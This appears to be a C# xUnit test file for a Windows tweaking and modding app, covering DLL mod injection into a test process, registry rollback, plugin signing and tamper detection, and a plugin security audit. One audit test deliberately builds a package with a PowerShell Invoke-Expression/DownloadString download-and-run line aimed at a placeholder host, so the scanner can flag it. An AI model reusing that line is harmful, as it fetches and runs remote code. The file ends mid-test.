using System.Diagnostics;
using System.IO;
using System.Windows;
using System.Windows.Media;
using WinTweakStudio.Models;
using WinTweakStudio.Services;
using WinTweakStudio.Themes;
using Xunit;

namespace MyTweakerStudio.Tests;

[Collection("WpfTheme")]
public class UnitTests
{
    private static string FindRepoRoot()
    {
        var dir = new DirectoryInfo(AppContext.BaseDirectory);
        while (dir != null)
        {
            if (File.Exists(Path.Combine(dir.FullName, "build.ps1")) &&
                Directory.Exists(Path.Combine(dir.FullName, "native-mod-sdk")))
            {
                return dir.FullName;
            }
            dir = dir.Parent;
        }
        throw new DirectoryNotFoundException("Repository root with build.ps1 not found.");
    }

    [Fact]
    public async Task MiniAppManager_FullLifecycle_StartsCapturesStdoutAndStopsCleanly()
    {
        var tempDir = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "mts_test_mini_" + Guid.NewGuid().ToString("N")[..8])).FullName;
        var memPath = Path.Combine(tempDir, "memory.mts");
        var scriptPath = Path.Combine(tempDir, "hello_wait.cmd");
        File.WriteAllText(scriptPath, "@echo off\r\necho MINIAPP_HELLO_130\r\nping -n 8 127.0.0.1 >nul\r\n");

        using var mgr = new MiniAppManager();
        var cfg = new MiniAppConfig
        {
            Id = "mini-test-01",
            Name = "Test Echo Runner",
            Category = "Утилиты",
            Description = "E2E temp cmd script",
            ExecutablePath = scriptPath,
            WorkingDirectory = tempDir,
            RunAsAdmin = false
        };

        try
        {
            var saveRes = WorkshopBridge.SaveMiniApp(memPath, cfg);
            Assert.True(saveRes.Ok, saveRes.Message);

            var dash = CoreBridge.GetDashboard(memPath);
            Assert.Contains(dash.Memory.MiniApps, a => a.Id == cfg.Id && a.Name == cfg.Name);

            var (ok, msg) = mgr.Start(cfg);
            Assert.True(ok, msg);
            Assert.True(mgr.IsRunning(cfg.Id));
            Assert.NotNull(mgr.GetPid(cfg.Id));

            // Wait up to 3s for stdout capture
            bool sawOutput = false;
            for (int i = 0; i < 30; i++)
            {
                var logs = mgr.GetLogs(cfg.Id);
                if (logs.Any(l => l.Contains("MINIAPP_HELLO_130", StringComparison.Ordinal)))
                {
                    sawOutput = true;
                    break;
                }
                await Task.Delay(100);
            }
            Assert.True(sawOutput, "Expected captured stdout line MINIAPP_HELLO_130 from MiniAppManager.");

            var (stopOk, stopMsg) = mgr.Stop(cfg.Id);
            Assert.True(stopOk, stopMsg);
            Assert.False(mgr.IsRunning(cfg.Id));

            var delRes = WorkshopBridge.DeleteMiniApp(memPath, cfg.Id);
            Assert.True(delRes.Ok, delRes.Message);

            var dashAfter = CoreBridge.GetDashboard(memPath);
            Assert.DoesNotContain(dashAfter.Memory.MiniApps, a => a.Id == cfg.Id);
        }
        finally
        {
            mgr.Stop(cfg.Id);
            try { Directory.Delete(tempDir, true); } catch { }
        }
    }

    [Fact]
    public async Task NativeModService_CompileValidateAttachLogDetach_EndToEnd()
    {
        var root = FindRepoRoot();
        var sampleCppPath = Path.Combine(root, "native-mod-sdk", "sample_hook_mod.cpp");
        var sourceCode = File.ReadAllText(sampleCppPath);

        var parsed = NativeModService.ParseWindhawkHeader(sourceCode);
        Assert.Equal("Sample Safe Hook Mod", parsed.Name);
        Assert.Contains("notepad.exe", parsed.Includes);

        var parsedYaml = NativeModService.ParseYamlSettings(
            "- logMode: verbose\n  $name: Log Mode\n  $options:\n  - quiet: Quiet\n  - verbose: Verbose\n- flag: true\n  $name: Flag");
        Assert.Equal(2, parsedYaml.Count);
        Assert.Equal("select", parsedYaml[0].FieldType);
        Assert.Equal("bool", parsedYaml[1].FieldType);

        var tempDir = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "mts_test_hook_" + Guid.NewGuid().ToString("N")[..8])).FullName;
        var outDll = Path.Combine(tempDir, "sample_test_hook.dll");
        Process? child = null;

        try
        {
            var compileRes = WorkshopBridge.CompileModCpp(sourceCode, "test-hook-mod", outDll);
            Assert.True(compileRes.Ok, $"C++ compile failed: {compileRes.Message}\n{compileRes.CompilerLog}");
            Assert.True(File.Exists(outDll));

            var valRes = WorkshopBridge.ValidateModDll(outDll);
            Assert.True(valRes.Ok, valRes.Message);
            Assert.Equal("x64", valRes.Arch);
            Assert.True(valRes.HasWhInit);
            Assert.True(valRes.HasWhUninit);
            Assert.True(valRes.HasWtsEngine);

            // Launch an isolated 64-bit benign target process
            child = Process.Start(new ProcessStartInfo
            {
                FileName = "powershell.exe",
                Arguments = "-NoProfile -Command \"Start-Sleep -Seconds 15\"",
                UseShellExecute = false,
                CreateNoWindow = true
            });
            Assert.NotNull(child);
            await Task.Delay(500);
            Assert.False(child!.HasExited);

            var attach = WorkshopBridge.AttachNativeMod(
                "test-hook-mod",
                outDll,
                [],
                [],
                new Dictionary<string, string> { ["sampleKey"] = "1" },
                (uint)child.Id);

            Assert.True(attach.Ok, $"Attach failed: {attach.Message} ({string.Join("; ", attach.Errors)})");
            Assert.Contains((uint)child.Id, attach.AttachedPids);
            Assert.False(child.HasExited, "Target process exited unexpectedly after DLL attach.");

            var logs = WorkshopBridge.GetNativeModLogs("test-hook-mod", outDll);
            Assert.True(logs.Ok);
            Assert.Contains((uint)child.Id, logs.ActivePids);
            Assert.Contains(logs.Logs, l => l.Line.Contains("Wh_ModInit", StringComparison.OrdinalIgnoreCase));

            var detach = WorkshopBridge.DetachNativeMod(outDll, (uint)child.Id);
            Assert.True(detach.Ok, $"Detach failed: {detach.Message} ({string.Join("; ", detach.Errors)})");
            Assert.Contains((uint)child.Id, detach.DetachedPids);
            Assert.False(child.HasExited, "Target process exited unexpectedly after DLL detach.");
        }
        finally
        {
            if (child != null)
            {
                try { if (!child.HasExited) child.Kill(true); child.Dispose(); } catch { }
            }
            try { Directory.Delete(tempDir, true); } catch { }
        }
    }

    [Fact]
    public void NativeModEngine_InvalidDllAndProtectedProcess_FailSafely()
    {
        var tempDir = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "mts_test_bad_" + Guid.NewGuid().ToString("N")[..8])).FullName;
        var bogusDll = Path.Combine(tempDir, "corrupt_mod.dll");
        File.WriteAllBytes(bogusDll, [0x01, 0x02, 0x03, 0x04, 0xFF]);

        try
        {
            var val = WorkshopBridge.ValidateModDll(bogusDll);
            Assert.False(val.Ok);

            var attachBad = WorkshopBridge.AttachNativeMod("bad-mod", bogusDll, [], [], null, (uint)Environment.ProcessId);
            Assert.False(attachBad.Ok);

            // Attempt against System PID 4 must be safely blocked
            var attachSys = WorkshopBridge.AttachNativeMod("sys-mod", bogusDll, [], [], null, 4);
            Assert.False(attachSys.Ok);
        }
        finally
        {
            try { Directory.Delete(tempDir, true); } catch { }
        }
    }

    [Fact]
    public void ThemeManager_PresetsAndAppModOverrides_ApplyDistinctBrushesAndNotify()
    {
        Exception? threadEx = null;
        var t = new Thread(() =>
        {
            try
            {
                if (Application.Current == null)
                {
                    new Application { ShutdownMode = ShutdownMode.OnExplicitShutdown };
                }

                Assert.True(ThemeManager.Presets.Count >= 6);
                Assert.Equal(ThemeManager.Presets.Count, ThemeManager.Presets.Select(p => p.BgHex).Distinct().Count());

                int notified = 0;
                ThemeManager.ThemeApplied += () => notified++;

                ThemeManager.Apply(new AppCustomization
                {
                    ThemeId = "obsidian-violet",
                    AccentHex = "#A58BFF",
                    Backdrop = "mica"
                }, null, null, force: true);
                var darkBg = ((SolidColorBrush)Application.Current!.Resources["BgBrush"]).Color;

                ThemeManager.Apply(new AppCustomization
                {
                    ThemeId = "frost-light",
                    AccentHex = "#6D5DF6",
                    Backdrop = "solid"
                }, null, null, force: true);
                var lightBg = ((SolidColorBrush)Application.Current.Resources["BgBrush"]).Color;

                Assert.NotEqual(darkBg, lightBg);
                Assert.Equal(255, lightBg.A); // solid backdrop keeps opaque background alpha
                Assert.True(notified >= 2);

                var mod = new WorkshopMod
                {
                    Id = "ui-override",
                    Kind = "app_mod",
                    Enabled = true,
                    AccentOverride = "#00F5D4",
                    HeroTitleOverride = "Cyber HUD",
                    HeroBadgeOverride = "HUD OVERRIDE"
                };
                ThemeManager.Apply(new AppCustomization { ThemeId = "obsidian-violet" }, null, [mod], force: true);
                var accent = ((SolidColorBrush)Application.Current.Resources["AccentBrush"]).Color;
                Assert.Equal(Color.FromRgb(0x00, 0xF5, 0xD4), accent);
                Assert.Equal(("Cyber HUD", "HUD OVERRIDE"), ThemeManager.ActiveHudOverrides);
            }
            catch (Exception ex)
            {
                threadEx = ex;
            }
        });
        t.SetApartmentState(ApartmentState.STA);
        t.Start();
        t.Join();
        if (threadEx != null) throw new Exception("STA ThemeManager test failed", threadEx);
    }

    [Fact]
    public void SystemDetails_PopulatesHardwareOsAndMemoryDiagnostics()
    {
        var tempDir = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "mts_test_sys_" + Guid.NewGuid().ToString("N")[..8])).FullName;
        var memPath = Path.Combine(tempDir, "memory.mts");
        try
        {
            var details = WorkshopBridge.GetSystemDetails(memPath);
            Assert.True(details.Ok, details.Message);
            Assert.False(string.IsNullOrWhiteSpace(details.OsName));
            Assert.False(string.IsNullOrWhiteSpace(details.CpuName));
            Assert.True(details.CpuCores > 0);
            Assert.True(details.RamTotalMb > 0);
            Assert.NotEmpty(details.Disks);
            Assert.Equal(PluginSystemService.CurrentAppVersion, details.AppVersion);
            Assert.Equal(PluginSystemService.CurrentAppVersion, details.CoreDllVersion);
        }
        finally
        {
            try { Directory.Delete(tempDir, true); } catch { }
        }
    }

    [Fact]
    public void EmergencyRecovery_NormalBootLeavesDesktopUntouched_AndRecoveryCreatesRegAndBat()
    {
        var tempDir = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "mts_test_rec_" + Guid.NewGuid().ToString("N")[..8])).FullName;
        var fakeDesktop = Directory.CreateDirectory(Path.Combine(tempDir, "FakeDesktop")).FullName;
        var memPath = Path.Combine(tempDir, "memory.mts");

        try
        {
            // Seed a baseline directly into memory.mts without touching real Windows registry
            var seed = new MemoryFile
            {
                SchemaVersion = 3,
                Baselines = new Dictionary<string, BaselineRecord>
                {
                    ["test-tweak"] = new BaselineRecord
                    {
                        TweakId = "test-tweak",
                        TweakName = "Sample Test Tweak",
                        CapturedUnix = 1700000000,
                        Entries =
                        [
                            new BaselineEntry
                            {
                                Hive = "HKCU",
                                Path = "Software\\MyTweakerStudioTest\\Sub",
                                ValueName = "TestDword",
                                Existed = true,
                                RegType = 4,
                                DataHex = "01000000"
                            }
                        ]
                    }
                }
            };
            File.WriteAllText(memPath, System.Text.Json.JsonSerializer.Serialize(seed));

            // 1. Normal boot: recovery folder MUST NOT appear
            var normalRes = WorkshopBridge.CheckAndPrepareRecovery(memPath, fakeDesktop, simulate: false);
            Assert.True(normalRes.Ok);
            Assert.False(normalRes.Triggered);
            Assert.False(Directory.Exists(Path.Combine(fakeDesktop, "MyTweakerStudio_Recovery")));

            // 2. Crash recovery flag present: folder MUST appear with .reg + .bat + README
            File.WriteAllText(Path.Combine(tempDir, "crash_recovery.flag"), "crash");
            var crashRes = WorkshopBridge.CheckAndPrepareRecovery(memPath, fakeDesktop, simulate: false);
            Assert.True(crashRes.Ok);
            Assert.True(crashRes.Triggered);
            var recDir = Path.Combine(fakeDesktop, "MyTweakerStudio_Recovery");
            Assert.True(Directory.Exists(recDir));
            var regText = File.ReadAllText(Path.Combine(recDir, "01_rollback_all.reg"));
            var batText = File.ReadAllText(Path.Combine(recDir, "02_rollback_all.bat"));
            Assert.Contains("Windows Registry Editor Version 5.00", regText);
            Assert.Contains("\"TestDword\"=dword:00000001", regText);
            Assert.Contains("reg import", batText);
            Assert.True(File.Exists(Path.Combine(recDir, "README_RECOVERY.txt")));
            Assert.False(File.Exists(Path.Combine(tempDir, "crash_recovery.flag")));
        }
        finally
        {
            try { Directory.Delete(tempDir, true); } catch { }
        }
    }

    [Fact]
    public void Localization_And_PackageSecurity_WorkAsExpected()
    {
        var tempDir = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "mts_test_loc_" + Guid.NewGuid().ToString("N")[..8])).FullName;
        var memPath = Path.Combine(tempDir, "memory.mts");
        var samplePs1 = Path.Combine(tempDir, "sample.ps1");
        File.WriteAllText(samplePs1, "Write-Output 'ok'");

        try
        {
            Loc.ApplySetting("en", notify: false);
            Assert.Equal("Windows Tweaks", Loc.T("nav_tweaks"));
            Assert.Equal("Services & Tasks", Loc.CategoryLabel("Services"));
            Assert.Contains("User Responsibility", Loc.EulaFullText(), StringComparison.OrdinalIgnoreCase);

            Loc.ApplySetting("ru", notify: false);
            Assert.Equal("Твики Windows", Loc.T("nav_tweaks"));
            Assert.Equal("Службы и Задачи", Loc.CategoryLabel("Services"));
            Assert.Contains("Ответственность пользователя", Loc.EulaFullText(), StringComparison.OrdinalIgnoreCase);

            var cfg = new AppCustomization { Language = "en", EulaAccepted = true };
            var save = CoreBridge.SaveCustomization(memPath, cfg);
            Assert.True(save.Ok, save.Message);
            var dash = CoreBridge.GetDashboard(memPath);
            Assert.Equal("en", dash.Memory.Customization.Language);
            Assert.True(dash.Memory.Customization.EulaAccepted);

            var secScript = WorkshopBridge.InspectPackageSecurity(samplePs1);
            Assert.True(secScript.Exists);
            Assert.Equal(64, secScript.Sha256.Length);
            Assert.False(secScript.IsSigned);

            var notepadPath = Path.Combine(Environment.SystemDirectory, "notepad.exe");
            if (File.Exists(notepadPath))
            {
                var secExe = WorkshopBridge.InspectPackageSecurity(notepadPath);
                Assert.True(secExe.Exists);
                Assert.Equal(64, secExe.Sha256.Length);
            }
        }
        finally
        {
            Loc.ApplySetting("auto", notify: false);
            try { Directory.Delete(tempDir, true); } catch { }
        }
    }

    [Fact]
    public void MtpPlugin_SignVerify_RejectsTampering_DetectsThirdParty_AndInstallsToMemory()
    {
        var tempDir = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "mts_test_mtp_" + Guid.NewGuid().ToString("N")[..8])).FullName;
        var keyDir1 = Path.Combine(tempDir, "keys1");
        var keyDir2 = Path.Combine(tempDir, "keys2");
        var memPath = Path.Combine(tempDir, "memory.mts");
        var mtpPath = Path.Combine(tempDir, "hotfix.mtp");
        var tamperedPath = Path.Combine(tempDir, "tampered.mtp");
        var backupPath = Path.Combine(tempDir, "author.mtkey");

        try
        {
            // 1. Keypair generation + DPAPI encryption at rest
            var (pubB64, fp) = PluginSystemService.GenerateDeveloperKeyPair(keyDir1);
            Assert.False(string.IsNullOrWhiteSpace(pubB64));
            Assert.Equal(16, fp.Length);
            Assert.True(PluginSystemService.HasLocalAuthorPrivateKey(keyDir1));

            // 2. Encrypted .mtkey backup export & restore into clean folder
            PluginSystemService.ExportEncryptedKeyBackup(backupPath, "StrongPass!2026", keyDir1);
            var restoredFp = PluginSystemService.ImportEncryptedKeyBackup(backupPath, "StrongPass!2026", keyDir2);
            Assert.Equal(fp, restoredFp);

            // 3. Sign .mtp package with restored DPAPI key
            var payload = new MtpPluginPayload
            {
                CustomTweaks =
                [
                    new CustomTweakSnapshot
                    {
                        Id = "mtp.test.tweak",
                        Name = "Test Plugin Tweak",
                        Description = "Safe test tweak delivered via .mtp",
                        Category = "Performance",
                        Ops = [new CustomRegistryOp { Hive = "HKCU", Path = @"Software\MyTweakerTest", ValueName = "Enabled", ValueType = "DWORD", OnValue = "1", OffValue = "0" }]
                    }
                ],
                Mods =
                [
                    new WorkshopMod
                    {
                        Id = "mtp.test.mod",
                        Kind = "windows_mod",
                        Name = "Test Plugin Mod",
                        Version = "1.0.1",
                        Description = "Delivered via signed plugin"
                    }
                ],
                CustomProfiles =
                [
                    new CustomProfile
                    {
                        Id = "mtp.test.profile",
                        Name = "Hotfix Bundle",
                        Description = "Profile from plugin",
                        TweakIds = ["mtp.test.tweak"]
                    }
                ]
            };

            var pkg = PluginSystemService.CreateSignedPackage(
                "Hotfix 1.3.1", "1.3.1", "AuthorTester", "Fixes edge bugs cleanly",
                payload, changelog: "• Fixed edge bug #1", keyDir: keyDir2);
            PluginSystemService.SavePackageToFile(mtpPath, pkg);

            // Verify against matching official public key -> OfficialAuthor
            var officialVerify = PluginSystemService.VerifyFile(mtpPath, officialPublicKeyOverrideB64: pubB64);
            Assert.Equal(MtpSignatureStatus.OfficialAuthor, officialVerify.Status);
            Assert.True(officialVerify.IsSignatureMathematicallyValid);
            Assert.True(officialVerify.IsOfficialAuthor);
            Assert.True(officialVerify.IsSafeToInstall);

            // Verify same package against app's real embedded public key -> ThirdPartyValid (cannot spoof official key!)
            var thirdPartyVerify = PluginSystemService.VerifyFile(mtpPath);
            Assert.Equal(MtpSignatureStatus.ThirdPartyValid, thirdPartyVerify.Status);
            Assert.True(thirdPartyVerify.IsSignatureMathematicallyValid);
            Assert.False(thirdPartyVerify.IsOfficialAuthor);

            // 4. Tamper with signed .mtp file -> must fail verification and block installation
            var raw = File.ReadAllText(mtpPath);
            var tampered = raw.Replace("Fixes edge bugs cleanly", "Fixes edge bugs hacked!");
            Assert.NotEqual(raw, tampered);
            File.WriteAllText(tamperedPath, tampered);

            var tamperVerify = PluginSystemService.VerifyFile(tamperedPath, officialPublicKeyOverrideB64: pubB64);
            Assert.Equal(MtpSignatureStatus.Tampered, tamperVerify.Status);
            Assert.False(tamperVerify.IsSafeToInstall);
            var blockedInstall = PluginSystemService.InstallPackage(memPath, tamperVerify.Package!, allowThirdParty: true, officialPublicKeyOverrideB64: pubB64);
            Assert.False(blockedInstall.Ok);

            // 5. Install valid package into isolated memory.mts
            var okInstall = PluginSystemService.InstallPackage(memPath, officialVerify.Package!, allowThirdParty: true, officialPublicKeyOverrideB64: pubB64);
            Assert.True(okInstall.Ok, okInstall.Message);
            Assert.Equal(1, okInstall.InstalledTweaks);
            Assert.Equal(1, okInstall.InstalledMods);
            Assert.Equal(1, okInstall.InstalledProfiles);

            var dash = CoreBridge.GetDashboard(memPath);
            Assert.Contains(dash.Memory.CustomTweaks, t => t.Id == "mtp.test.tweak");
            Assert.Contains(dash.Memory.Mods, m => m.Id == "mtp.test.mod");
            Assert.Contains(dash.Memory.CustomProfiles, p => p.Id == "mtp.test.profile");

            // 6. Enforce min_app_version gating (1.3.2 security fix) & unsafe ID blocking
            var futurePkg = PluginSystemService.CreateSignedPackage(
                "Future Plugin", "2.0.0", "AuthorTester", "Needs newer app",
                new MtpPluginPayload(), keyDir: keyDir2, minAppVersion: "9.9.0");
            var updateVer = PluginSystemService.VerifyPackage(futurePkg, officialPublicKeyOverrideB64: pubB64);
            Assert.Equal(MtpSignatureStatus.UpdateRequired, updateVer.Status);
            Assert.False(updateVer.IsSafeToInstall);
            var blockedUpdate = PluginSystemService.InstallPackage(memPath, futurePkg, allowThirdParty: true, officialPublicKeyOverrideB64: pubB64);
            Assert.False(blockedUpdate.Ok);

            Assert.True(PluginSystemService.CompareSemVer("2.0.0", "1.4.0") > 0);
            Assert.Equal(0, PluginSystemService.CompareSemVer("1.4.0", PluginSystemService.CurrentAppVersion));
            Assert.False(PluginSystemService.IsSafeIdentifier("../evil"));
            Assert.False(PluginSystemService.IsSafeIdentifier(@"bad\path"));
            Assert.True(PluginSystemService.IsSafeIdentifier("seiiertags.notif_styler-1"));
            Assert.True(NotificationStylerService.Presets.Count >= 5);
        }
        finally
        {
            try { Directory.Delete(tempDir, true); } catch { }
        }
    }

    [Fact]
    public void LatencyBenchmark_AutoReapplyGuard_And_TrustedInstallerGuardrails_Work()
    {
        var tempDir = Path.Combine(Path.GetTempPath(), $"wts_v140_test_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempDir);
        var memPath = Path.Combine(tempDir, "memory.mts");
        try
        {
            // 1. Latency benchmark returns valid metrics
            var snap = CoreBridge.MeasureLatency();
            Assert.True(snap.Ok, snap.Message);
            Assert.InRange(snap.Score, 10u, 100u);
            Assert.True(snap.SleepAvgMs > 0);
            Assert.True(snap.TimerResolutionMs > 0);

            // 2. Saving latency_before & toggling auto_reapply persists cleanly in memory.mts
            var saveRes = CoreBridge.SaveLatencyBefore(memPath, snap);
            Assert.True(saveRes.Ok, saveRes.Message);
            var guardEnable = CoreBridge.SetAutoReapply(memPath, true);
            Assert.True(guardEnable.Ok, guardEnable.Message);

            var dash = CoreBridge.GetDashboard(memPath);
            Assert.True(dash.Memory.AutoReapplyEnabled);
            Assert.NotNull(dash.Memory.LatencyBefore);
            Assert.Equal(snap.Score, dash.Memory.LatencyBefore!.Score);
            Assert.Contains(dash.Tweaks, t => t.Id == "drv-gpu-mpo-off");
            Assert.True(dash.Presets.Count >= 8);

            // 3. Running guard check on clean state succeeds with 0 drift
            var checkRes = CoreBridge.CheckAndReapplyGuard(memPath);
            Assert.True(checkRes.Ok, checkRes.Message);

            // 4. TrustedInstaller engine refuses critical OS root/service targets
            var blockedFile = CoreBridge.RunTrustedInstaller("delete_file", @"C:\Windows\System32");
            Assert.False(blockedFile.Ok);
            var blockedSvc = CoreBridge.RunTrustedInstaller("disable_service", "RpcSs");
            Assert.False(blockedSvc.Ok);
        }
        finally
        {
            try { Directory.Delete(tempDir, true); } catch { }
        }
    }

    [Fact]
    public void PluginSecurityAudit_FlagsSuspiciousPowerShell_And_ApprovesCleanSignedMtp()
    {
        var tempDir = Path.Combine(Path.GetTempPath(), $"wts_audit_test_{Guid.NewGuid():N}");
        var keyDir = Path.Combine(tempDir, "keys");
        Directory.CreateDirectory(keyDir);
        try
        {
            var (pubB64, _) = PluginSystemService.GenerateDeveloperKeyPair(keyDir);
            var cleanPkg = PluginSystemService.CreateSignedPackage(
                "Clean Safe Pack", "1.0.0", "Seiiertags", "Clean HKCU pack",
                new MtpPluginPayload
                {
                    CustomTweaks =
                    [
                        new CustomTweakSnapshot
                        {
                            Id = "clean.audit.tweak", Name = "Clean", Description = "Safe",
                            Ops = [new CustomRegistryOp { Hive = "HKCU", Path = @"Software\MyTweakerTest", ValueName = "V", ValueType = "DWORD", OnValue = "1", OffValue = "0" }]
                        }
                    ]
                }, keyDir: keyDir);

            var verifyClean = PluginSystemService.VerifyPackage(cleanPkg, officialPublicKeyOverrideB64: pubB64);
            var auditClean = PluginSystemService.AuditPackageSecurity(cleanPkg, verifyClean);
            Assert.True(auditClean.IsRecommendedSafe);
            Assert.Empty(auditClean.Warnings);

            var riskyPkg = PluginSystemService.CreateSignedPackage(
                "Risky Script Pack", "1.0.0", "Seiiertags", "Downloads script",
                new MtpPluginPayload
                {
                    Mods =
                    [
                        new WorkshopMod
                        {
                            Id = "risky.audit.mod", Name = "Risky", Kind = "script_mod",
                            ScriptOn = "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.invalid/a.ps1')",
                            ScriptOff = "Write-Output ok"
                        }
                    ]
                }, keyDir: keyDir);

            var verifyRisky = PluginSystemService.VerifyPackage(riskyPkg, officialPublicKeyOverrideB64: pubB64);
            var auditRisky = PluginSystemService.AuditPackageSecurity(riskyPkg, verifyRisky);
            Assert.False(auditRisky.IsRecommendedSafe);
            Assert.NotEmpty(auditRisky.Warnings);
        }
        finally
        {
            try { Directory.Delete(tempDir, true); } catch { }
        }
    }

    [Fact]
    public void WpfAnimations_FadeSlideIn_And_AllViewsConstructCleanly()
    {
        Exception? threadEx = null;
        var t = new Thread(() =>
        {
            var tempDir = Directory.CreateTempSubdirectory("wts_ui_test_").FullName;
            var memPath = Path.Combine(tempDir, "memory.mts");
            try
            {
                var disp = System.Windows.Threading.Dispatcher.CurrentDispatcher;
                SynchronizationContext.SetSynchronizationContext(new System.Windows.Threading.DispatcherSynchronizationContext(disp));
                if (System.Windows.Application.Current == null)
                {
                    _ = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
                }
                if (!System.Windows.Application.Current!.Resources.Contains("PrimaryBtn"))
                {
                    var appXamlPath = Path.GetFullPath(Path.Combine(AppContext.BaseDirectory, "..", "..", "..", "..", "..", "desktop-host", "App.xaml"));
                    var rawXaml = File.ReadAllText(appXamlPath);
                    int start = rawXaml.IndexOf("<ResourceDictionary", StringComparison.Ordinal);
                    int end = rawXaml.LastIndexOf("</ResourceDictionary>", StringComparison.Ordinal);
                    var rdXaml = rawXaml.Substring(start, end - start + "</ResourceDictionary>".Length)
                        .Replace("<ResourceDictionary>", "<ResourceDictionary xmlns=\"http://schemas.microsoft.com/winfx/2006/xaml/presentation\" xmlns:x=\"http://schemas.microsoft.com/winfx/2006/xaml\">");
                    var rd = (System.Windows.ResourceDictionary)System.Windows.Markup.XamlReader.Parse(rdXaml);
                    System.Windows.Application.Current.Resources.MergedDictionaries.Add(rd);
                }
                Anim.EnsureInitialized();

                var state = new WinTweakStudio.Services.AppState(memPath);
                var payload = CoreBridge.GetDashboard(memPath);
                typeof(WinTweakStudio.Services.AppState).GetProperty("Payload")!.SetValue(state, payload);
                var hostWin = new System.Windows.Window { Width = 400, Height = 260, ShowInTaskbar = false, Left = -10000, Top = -10000 };

                // Verify all views parse XAML cleanly with no duplicate names or broken triggers
                _ = new WinTweakStudio.Views.DashboardView(state);
                _ = new WinTweakStudio.Views.TweaksView(state);
                _ = new WinTweakStudio.Views.WorkshopView(state, hostWin);
                _ = new WinTweakStudio.Views.AutomationView(state);
                _ = new WinTweakStudio.Views.MemoryView(state);
                _ = new WinTweakStudio.Views.AchievementsView(state);
                _ = new WinTweakStudio.Views.SystemInfoView(state);
                _ = new WinTweakStudio.Views.CustomizationView(state, hostWin);

                // Verify theme-tinted button brushes & adaptive PrimaryBtn foreground contrast
                ThemeManager.Apply(new AppCustomization { ThemeId = "cyber-cyan", AccentHex = "#00F5D4" }, force: true);
                Assert.True(System.Windows.Application.Current!.Resources.Contains("BtnBgBrush"));
                Assert.True(System.Windows.Application.Current!.Resources.Contains("BtnBorderBrush"));
                Assert.True(System.Windows.Application.Current!.Resources.Contains("OpaqueBgBrush"));
                var fgBright = ((System.Windows.Media.SolidColorBrush)System.Windows.Application.Current!.Resources["PrimaryBtnFgBrush"]).Color;
                Assert.True(fgBright.R < 40 && fgBright.G < 40);

                // Verify Anim.FadeSlideIn re-entry & AnimationMultiplier="off" settle cleanly
                var border = new System.Windows.Controls.Border { Width = 100, Height = 50 };
                ThemeManager.Apply(new AppCustomization { AnimationSpeed = "smooth" }, force: true);
                Anim.FadeSlideIn(border, 12, 0);
                Anim.FadeSlideIn(border, 8, 20); // re-entrant call must not throw
                ThemeManager.Apply(new AppCustomization { AnimationSpeed = "off" }, force: true);
                Anim.FadeSlideIn(border, 12, 0);
                Assert.Equal(1.0, border.Opacity);

                // Verify PrimaryBtn foreground in Frost Light, off-mode hover skip, and AttachHoverLift tag/unload reset
                ThemeManager.Apply(new AppCustomization { ThemeId = "frost-light", AccentHex = "#6D5DF6", AnimationSpeed = "off" }, force: true);
                var panel = new System.Windows.Controls.StackPanel();
                var btn = new System.Windows.Controls.Button { Content = "Apply", Style = (System.Windows.Style)System.Windows.Application.Current.Resources["PrimaryBtn"] };
                var card = new System.Windows.Controls.Border { Width = 120, Height = 60, Tag = "user-tag" };
                panel.Children.Add(btn);
                panel.Children.Add(card);
                hostWin.Content = panel;
                hostWin.Show();

                static void Pump(int ms)
                {
                    var frame = new System.Windows.Threading.DispatcherFrame();
                    var timer = new System.Windows.Threading.DispatcherTimer(System.Windows.Threading.DispatcherPriority.Background) { Interval = TimeSpan.FromMilliseconds(ms) };
                    timer.Tick += (_, _) => { timer.Stop(); frame.Continue = false; };
                    timer.Start();
                    System.Windows.Threading.Dispatcher.PushFrame(frame);
                }

                Pump(60);
                hostWin.UpdateLayout();
                btn.RaiseEvent(new System.Windows.Input.MouseEventArgs(System.Windows.Input.Mouse.PrimaryDevice, 0) { RoutedEvent = System.Windows.UIElement.MouseEnterEvent });
                Pump(80);
                var scale = (System.Windows.Media.ScaleTransform)btn.Template.FindName("bdScale", btn);
                Assert.Equal(1.0, scale.ScaleX, precision: 3);

                static System.Windows.Controls.TextBlock? FindTb(System.Windows.DependencyObject root)
                {
                    for (int i = 0; i < System.Windows.Media.VisualTreeHelper.GetChildrenCount(root); i++)
                    {
                        var ch = System.Windows.Media.VisualTreeHelper.GetChild(root, i);
                        if (ch is System.Windows.Controls.TextBlock tb) return tb;
                        var rec = FindTb(ch);
                        if (rec != null) return rec;
                    }
                    return null;
                }
                var tbColor = Assert.IsType<System.Windows.Media.SolidColorBrush>(FindTb(btn)!.Foreground).Color;
                Assert.Equal(System.Windows.Media.Colors.White, tbColor);

                ThemeManager.Apply(new AppCustomization { ThemeId = "obsidian-violet", AccentHex = "#A58BFF", AnimationSpeed = "smooth" }, force: true);
                Anim.AttachHoverLift(card, -2.5, 1.006);
                Assert.Equal("user-tag", card.Tag);
                card.RaiseEvent(new System.Windows.Input.MouseEventArgs(System.Windows.Input.Mouse.PrimaryDevice, 0) { RoutedEvent = System.Windows.UIElement.MouseEnterEvent });
                Pump(180);
                var tg = Assert.IsType<System.Windows.Media.TransformGroup>(card.RenderTransform);
                Assert.Equal(4, tg.Children.Count);
                panel.Children.Remove(card);
                Pump(40);
                Assert.Equal(0.0, ((System.Windows.Media.TranslateTransform)tg.Children[2]).Y, precision: 3);
                Assert.Equal(1.0, ((System.Windows.Media.ScaleTransform)tg.Children[3]).ScaleX, precision: 3);

                // Verify SaveCustomizationAsync updates Payload.Memory.Customization BEFORE Loc.LanguageChanged fires
                Loc.ApplySetting("ru", notify: false);
                string? observedLangDuringEvent = null;
                void Handler() => observedLangDuringEvent = state.Payload.Memory.Customization.Language;
                Loc.LanguageChanged += Handler;
                try
                {
                    var task = state.SaveCustomizationAsync(new AppCustomization { Language = "en" }, hostWin);
                    while (!task.IsCompleted) Pump(15);
                    task.GetAwaiter().GetResult();
                    Assert.Equal("en", observedLangDuringEvent);
                }
                finally
                {
                    Loc.LanguageChanged -= Handler;
                    Loc.ApplySetting("ru", notify: false);
                }

                // Verify TweaksView progressively loads cards on scroll instead of building all 100+ upfront
